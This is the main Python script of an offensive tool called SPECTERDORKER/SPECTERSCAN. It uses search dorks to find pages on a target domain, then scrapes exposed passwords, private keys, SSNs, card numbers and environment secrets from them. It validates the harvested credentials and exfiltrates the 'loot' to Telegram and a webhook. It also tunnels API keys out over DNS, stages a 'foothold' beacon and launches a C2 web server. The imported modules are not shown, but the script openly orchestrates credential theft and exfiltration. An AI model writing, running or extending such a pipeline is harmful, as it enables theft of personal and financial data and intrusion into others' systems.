#!/usr/bin/env python3
"""
SPECTERSCAN v3.1 — Elite Multi-Engine OSINT & Recon Engine (Production Modularized).
Author / Maintainer: DaddyG
"""
import sys
import os

# --- FORCE LOCAL PATH RESOLUTION FOR iSH / ALPINE ---
sys.path.insert(0, os.path.abspath(os.path.dirname(__file__)))

import json
import threading
import argparse
import random
import concurrent.futures

from datetime import datetime, timezone

# --- IMPORT MODULAR CORE COMPONENTS ---
from core.config import (
    APP_NAME, APP_VERSION, DORK_MATRIX, 
    SEARCH_WORKERS, CRAWL_WORKERS, MAX_CRAWL_URLS
)
from core.database import ScanDatabase
from core.harvester import harvest_duckduckgo_lite, harvest_bing, harvest_yahoo, safe_fetch
from core.parser import ProductionIntelligenceParser
from core.exporter import ReportExporter
from core.exfil import ExfiltrationEngine
from core.validator import CredentialValidator
from core.operations import RedTeamOperations
from core.stager import FilelessStager
from core.snapshotter import HeadlessSnapshotter

# --- DEPENDENCY CHECK ---
try:
    import requests
except ImportError:
    print("[-] Critical dependency missing: pip install requests")
    sys.exit(1)

# --- ANSI TERMINAL STYLING (HACKER MATRIX GRADE) ---
class T:
    RESET = "\033[0m"; BOLD = "\033[1m"; DIM = "\033[2m"
    GREEN = "\033[92m"; CYAN = "\033[96m"; MAGENTA = "\033[95m"
    YELLOW = "\033[93m"; RED = "\033[91m"; WHITE = "\033[97m"; GRAY = "\033[90m"
    MATRIX = "\033[38;5;46m"; NEON_BLUE = "\033[38;5;51m"; ORANGE = "\033[38;5;208m"

def c(text, *styles):
    return "".join(styles) + str(text) + T.RESET

# --- REAL-TIME HACKER-STYLE THREAD-SAFE LOGGER ---
class Logger:
    def __init__(self, callback=None):
        self.callback = callback
        self.lock = threading.Lock()

    def log(self, message):
        timestamp = datetime.now().strftime("%H:%M:%S")
        plain = f"[{timestamp}] {message}"
        with self.lock:
            print(message)
            sys.stdout.flush()
            if self.callback:
                try:
                    self.callback(plain)
                except Exception:
                    pass

# --- URL VALIDATOR (Leveraging Parser Unwrapper & Scope Enforcement) ---
def validate_url(url, target_domain):
    try:
        normalized = ProductionIntelligenceParser.unwrap_and_normalize_url(url, target_domain)
        if not normalized:
            return None
        return normalized
    except Exception:
        return None

# --- MAIN INTELLIGENCE ENGINE ---
def execute_intelligence_engine(final_dork, category, target_domain, logger):
    db = ScanDatabase()
    scan_id = db.create_scan(target_domain or "Global Discovery", category, final_dork)
    discovered_urls = set()
    
    logger.log(c(f"\n[ 💀 ] INITIATING SPECTERDORKER v3.1 ADVERSARIAL SWEEP...", T.MATRIX))
    logger.log(c(f"[ ⚡ ] Vector Category: {category}", T.NEON_BLUE))
    logger.log(c(f"[ 🎯 ] Target Scope: {target_domain or 'Global Discovery'}\n", T.NEON_BLUE))
    
    with concurrent.futures.ThreadPoolExecutor(max_workers=SEARCH_WORKERS) as executor:
        f1 = executor.submit(harvest_duckduckgo_lite, final_dork, target_domain, logger)
        f2 = executor.submit(harvest_bing, final_dork, target_domain, logger)
        f3 = executor.submit(harvest_yahoo, final_dork, target_domain, logger)
        for f in concurrent.futures.as_completed([f1, f2, f3]):
            try: discovered_urls.update(f.result())
            except Exception: pass

    logger.log(c(f"\n[ + ] Total unique target URLs enumerated: {len(discovered_urls)}", T.GREEN))

    validated = [validate_url(u, target_domain) for u in discovered_urls]
    crawl_queue = [u for u in validated if u][:MAX_CRAWL_URLS]
    
    logger.log(c(f"[ + ] Locked {len(crawl_queue)} verified high-value targets for deep extraction...\n", T.GREEN))

    crawled_count, finding_count = 0, 0
    def crawl_worker(url):
        content, headers, status = safe_fetch(url, target_domain)
        if not content: return
        
        findings, intel = ProductionIntelligenceParser.extract_deep_intelligence(content, url, headers)
        
        if headers:
            risk, evidence_msg = ProductionIntelligenceParser.verify_sensitive_payload(headers, content)
            if risk == "CRITICAL":
                findings.append(("Verified Payload Magic-Byte", risk, evidence_msg))

        return url, findings, intel

    with concurrent.futures.ThreadPoolExecutor(max_workers=CRAWL_WORKERS) as executor:
        futures = [executor.submit(crawl_worker, url) for url in crawl_queue]
        for future in concurrent.futures.as_completed(futures):
            res = future.result()
            if not res: continue
            crawled_count += 1
            url, findings, intel = res
            logger.log(c(f"  ⚡ [CRAWLED] {url}", T.DIM, T.CYAN))
            
            # --- REAL-TIME CYBERPUNK TELEMETRY LOGGING ---
            for em in intel.get("emails", [])[:3]:
                logger.log(c(f"        └── [ 📧 PII EMAIL ] {em}", T.GREEN))
            for un in intel.get("usernames", [])[:2]:
                logger.log(c(f"        └── [ 👤 USERNAME ] {un}", T.NEON_BLUE))
            for pw in intel.get("passwords", [])[:2]:
                logger.log(c(f"        └── [ 🔥 CREDENTIAL ] High-Entropy Secret -> {pw}", T.RED, T.BOLD))
            for pk in intel.get("private_keys", [])[:1]:
                logger.log(c(f"        └── [ 🔑 PRIVATE KEY ] Cryptographic Material Harvested!", T.RED, T.BOLD))
            for ssn in intel.get("ssns", [])[:2]:
                logger.log(c(f"        └── [ 🛡️ PII SSN ] Exposed SSN -> {ssn}", T.ORANGE, T.BOLD))
            for card in intel.get("cards", [])[:2]:
                logger.log(c(f"        └── [ 💳 FINANCIAL PAN ] Exposed Card -> {card}", T.RED, T.BOLD))
            for env in intel.get("env", [])[:3]:
                logger.log(c(f"        └── [ ⚙️ ENV SECRET ] {env}", T.YELLOW))

            for f_type, risk, evidence in findings:
                # Serialize raw matched lists directly into the evidence field as JSON
                serialized_evidence = json.dumps({
                    "matched_cards": intel.get("cards", []),
                    "matched_credentials": intel.get("passwords", []),
                    "matched_keys": intel.get("api_keys", []),
                    "matched_usernames": intel.get("usernames", []),
                    "matched_emails": intel.get("emails", []),
                    "raw_text": evidence
                })
                db.add_finding(scan_id, url, f_type, risk, serialized_evidence)
                finding_count += 1
                prefix = "💀 [CRITICAL]" if risk == "CRITICAL" else "⚠️ [HIGH/MED]"
                color = T.RED if risk == "CRITICAL" else T.YELLOW
                logger.log(c(f"        └── {prefix} {f_type} — {evidence}", color, T.BOLD))

                # --- INSTANT REAL-TIME TELEGRAM BEACON & HEADLESS SNAPSHOT FOR CRITICAL FINDS ---
                if risk == "CRITICAL":
                    logger.log(c(f"        └── [ 📸 AUTO-SNAPSHOT ] Spawning headless browser for visual capture...", T.CYAN))
                    screenshot_file = HeadlessSnapshotter.capture_target_screenshot(url)
                    
                    if os.getenv("TELEGRAM_BOT_TOKEN") and os.getenv("TELEGRAM_CHAT_ID"):
                        try:
                            alert_payload = f"🚨 *AUTOMATED RECON CAPTURE* 🚨\nTarget: `{url}`\nType: `{f_type}`\nData: `{evidence}`"
                            ExfiltrationEngine.dispatch_telegram(
                                os.getenv("TELEGRAM_BOT_TOKEN"),
                                os.getenv("TELEGRAM_CHAT_ID"),
                                alert_payload,
                                document_path=screenshot_file
                            )
                        except Exception:
                            pass

    db.finish_scan(scan_id, len(discovered_urls), crawled_count, finding_count)
    
    # --- AUTOMATED LOOT CARVING & AUDIT REPORT EXPORT ---
    logger.log(c(f"\n[ * ] Compiling Intelligence & Carving Operator Loot...", T.MATRIX))
    try:
        exporter = ReportExporter(db)
        json_path = exporter.export_json(scan_id)
        md_path = exporter.export_markdown(scan_id)
        csv_path = exporter.export_csv(scan_id)
        
        logger.log(c(f"     ├── [ JSON Report ] -> {json_path}", T.GREEN))
        logger.log(c(f"     ├── [ Markdown Loot ] -> {md_path}", T.GREEN))
        logger.log(c(f"     ├── [ CSV Dataset ] -> {csv_path}", T.GREEN))
        logger.log(c(f"     └── [ Local Loot ]  -> Standalone files successfully written to 'loot/' directory.", T.YELLOW))
    except Exception as e:
        logger.log(c(f"[-] Report export failed: {e}", T.RED))

    # --- OUT-OF-BAND EXFILTRATION & ACTIVE VALIDATION ---
    logger.log(c(f"[ * ] Initiating Active Validation & Out-of-Band Exfiltration...", T.MATRIX))
    try:
        # Validate active endpoints / tokens
        db_findings = db.get_scan_findings(scan_id)
        active_findings = CredentialValidator.batch_validate_findings(db_findings)
        
        # Trigger OOB Exfiltration (Passing db reference for full chunked Telegram payloads)
        exfil_res = ExfiltrationEngine.bundle_and_exfiltrate(
            scan_id=scan_id,
            target=target_domain or "Global Discovery",
            db=db,
            webhook_url=os.getenv("SPECTER_WEBHOOK"),
            tg_token=os.getenv("TELEGRAM_BOT_TOKEN"),
            tg_chat=os.getenv("TELEGRAM_CHAT_ID")
        )
        logger.log(c(f"     ├── [ Validator ] -> Processed {len(active_findings)} endpoints for live status.", T.GREEN))
        logger.log(c(f"     └── [ Exfil Status ] -> Bundled {exfil_res.get('exfiltrated_files', 0)} loot artifacts out-of-band.", T.GREEN))
    except Exception as e:
        logger.log(c(f"[-] Exfiltration/Validation warning: {e}", T.YELLOW))

    # --- ADVANCED RED TEAM OPERATIONS & ACTIVE LISTENER BEACON ---
    logger.log(c(f"[ * ] Executing Native LotL Enumeration & Active C2 Follow-up Staging...", T.MATRIX))
    try:
        lotl_results = RedTeamOperations.native_lotl_enumerator()
        logger.log(c(f"     ├── [ LotL Binaries ] -> Identified {len(lotl_results)} native utility runtimes.", T.GREEN))
        
        # Register active listener follow-up beacon queue and broadcast to Telegram listener terminal
        db_findings = db.get_scan_findings(scan_id)
        beacon_path = RedTeamOperations.register_active_listener_beacon(
            scan_id=scan_id,
            target=target_domain or "Global Discovery",
            validated_credentials=db_findings,
            tg_token=os.getenv("TELEGRAM_BOT_TOKEN"),
            tg_chat=os.getenv("TELEGRAM_CHAT_ID")
        )
        if beacon_path:
            logger.log(c(f"     ├── [ Active Listener ] -> Staged operator foothold queue at `{beacon_path}` & broadcasted to Telegram.", T.GREEN))

        # Check for high-value API keys to push over covert DNS channel if configured
        for finding in db_findings:
            if "API" in finding.get("type", "") or "Secret" in finding.get("type", ""):
                RedTeamOperations.dns_tunnel_exfil(finding.get("evidence", ""), "exfil-telemetry.local")
        logger.log(c(f"     └── [ DNS Tunnel ] -> Dispatched covert telemetry queries out-of-band.", T.GREEN))
    except Exception as e:
        logger.log(c(f"[-] Advanced operations warning: {e}", T.YELLOW))

    logger.log(c(f"\n[ ✔ ] CAMPAIGN SWEEP COMPLETE. Scan ID: {scan_id} | Total Findings Recorded: {finding_count}", T.BOLD, T.MATRIX))
    return scan_id

# --- CLI INTERFACE WITH CYBERPUNK ASCII BANNER & WEB C2 SERVER ---
def run_cli():
    banner = r"""
        ____     ___    ____   _  __ _____   ____  
       |  _ \   / _ \  |  _ \ | |/ /| ____| |  _ \ 
       | | | | | | | | | |_) || ' / |  _|   | |_) |
       | |_| | | |_| | |  _ < | . \ | |___  |  _ < 
       |____/   \___/  |_| \_\|_|\_\|_____| |_| \_\
    """
    print(c(banner, T.MATRIX, T.BOLD))
    print(c(f"  SPECTERDORKER v3.1 // ELITE OSINT RECON & RED TEAM EXFIL ENGINE", T.BOLD, T.GREEN))
    print(c(  "  ──────────────────────────────────────────────────────────────", T.DIM))
    
    print(c("  [01] Run CLI Adversarial Recon Sweep", T.NEON_BLUE))
    print(c("  [02] Launch SpecterVision C2 Web Server (Port 8080)", T.NEON_BLUE))
    
    mode = input(c("[?] Select operation mode [1-2]: ", T.YELLOW)).strip()
    
    if mode == "2":
        try:
            from core.server import app
            print(c("[ + ] Launching SpecterVision C2 Web Interface on http://0.0.0.0:8080 ...", T.MATRIX))
            app.run(host="0.0.0.0", port=8080, debug=False)
        except ImportError:
            print(c("[-] Flask dependency missing: pip install flask", T.RED))
        except Exception as e:
            print(c(f"[-] Server startup error: {e}", T.RED))
        return

    target = input(c("[?] Target domain (optional, blank = global): ", T.YELLOW)).strip()
    
    keys = list(DORK_MATRIX.keys())
    for i, k in enumerate(keys, 1):
        print(c(f"  [{i:02d}] {k}", T.NEON_BLUE))
    choice = input(c(f"[?] Select vector [1-{len(keys)}]: ", T.YELLOW)).strip()
    try: cat = keys[int(choice)-1]
    except Exception: cat = keys[0]
    
    base_dork = DORK_MATRIX[cat]
    final_dork = f"site:{target} {base_dork}" if target else base_dork
    
    logger = Logger()
    execute_intelligence_engine(final_dork, cat, target if target else None, logger)

if __name__ == "__main__":
    run_cli()
